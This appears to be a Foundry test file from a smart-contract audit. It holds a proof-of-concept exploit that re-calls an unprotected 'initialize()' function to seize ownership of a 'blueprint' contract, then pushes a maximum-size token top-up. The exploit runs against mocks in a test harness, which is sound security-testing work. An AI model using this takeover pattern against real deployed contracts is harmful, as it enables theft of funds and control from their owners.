// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Attempt re-initialization from attacker
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "re-initialization should succeed");

        // If reinit succeeded, attacker is owner
        assertEq(blueprint.owner(), attacker, "attacker should be owner");

        _testMaxTopUp(attacker);
    }

    function _testMaxTopUp(address attacker) private {
        mockToken.mint(attacker, type(uint256).max);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), type(uint256).max);
        vm.stopPrank();
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), type(uint256).max);
    }
}
